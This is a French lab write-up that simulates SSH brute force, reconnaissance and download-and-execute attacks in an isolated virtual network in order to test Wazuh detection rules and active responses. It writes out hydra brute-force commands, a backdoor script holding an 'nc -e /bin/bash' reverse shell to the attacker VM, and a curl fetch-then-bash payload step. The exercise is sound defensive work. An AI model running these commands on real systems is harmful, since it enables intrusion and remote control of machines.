# Simulation d'attaque (Jobs 04 à 06)

> Laboratoire isolé (NAT VMware 192.168.159.0/24). Compte de test volontairement faible,
> créé uniquement pour l'exercice. Ne pas reproduire sur un système réel.

| Machine | IP |
|---|---|
| kali-like-vm (attaquant) | 192.168.159.132 |
| victim-vm (cible) | 192.168.159.131 |

## 1. Préparation de la cible (victim-vm)

```bash
useradd -m -s /bin/bash stagiaire
echo 'stagiaire:azerty123' | chpasswd
```

## 2. Brute-force SSH — T1110 (kali-like-vm)

```bash
for i in $(seq 1 20); do echo "wrongpass$i"; done > wrong.txt
hydra -l stagiaire -P wrong.txt -t 4 ssh://192.168.159.131
```

Détection : 5760 (échecs) → **5763** brute-force (niveau 10).
Réponse active : `firewall-drop` bloque 192.168.159.132 pendant 180 s.

## 3. Accès et reconnaissance — T1078 / T1082

```bash
sshpass -p 'azerty123' ssh -o StrictHostKeyChecking=no stagiaire@192.168.159.131 \
  "id; uname -a; cat /etc/passwd > /dev/null; \
   echo 'nc -e /bin/bash 192.168.159.132 4444' > /tmp/backdoor.sh; chmod +x /tmp/backdoor.sh"
```

Détection : 5715 (connexion réussie, niveau 3), 80792 (commandes), 554 (`/tmp/backdoor.sh`).

## 4. Download & Execute — T1105 / T1059.004

```bash
# kali-like-vm : servir le payload (inoffensif, voir payload.sh)
cd attack && python3 -m http.server 8000

# depuis kali-like-vm, en tant que stagiaire sur la cible
sshpass -p 'azerty123' ssh stagiaire@192.168.159.131 \
  "curl -s http://192.168.159.132:8000/payload.sh -o /tmp/evil2.sh; sleep 15; ls -l /tmp/evil2.sh; bash /tmp/evil2.sh"
```

Détection : **100200** (niveau 12) et **100201** (niveau 13).
Réponse active : `remove-threat.py` supprime le fichier (~7 s après l'alerte).

Résultat attendu avec 15 s d'attente :

```
ls: impossible d'accéder à '/tmp/evil2.sh': Aucun fichier ou dossier de ce type
```

Avec 5 s d'attente, le payload s'exécute avant d'être supprimé : Wazuh fait de la
**réponse**, pas de la **prévention**.

## 5. Corrélation échecs → succès (règles 100300 / 100301)

Cas 1 — mot de passe trouvé **avant** le seuil de 5763 (7 essais) → **100301** :

```bash
printf "123456\npassword\nadmin\nroot\nqwerty\nletmein\nazerty123\n" > pass.txt
hydra -l stagiaire -P pass.txt -t 1 ssh://192.168.159.131
sshpass -p 'azerty123' ssh stagiaire@192.168.159.131 id
```

Cas 2 — succès **après** l'alerte brute-force → **100300**.
firewall-drop bloque l'IP 180 s : attendre la levée du blocage (timeframe de 600 s).

```bash
hydra -l stagiaire -P wrong.txt -t 4 ssh://192.168.159.131   # 5763 + blocage
sleep 190
sshpass -p 'azerty123' ssh stagiaire@192.168.159.131 id
```
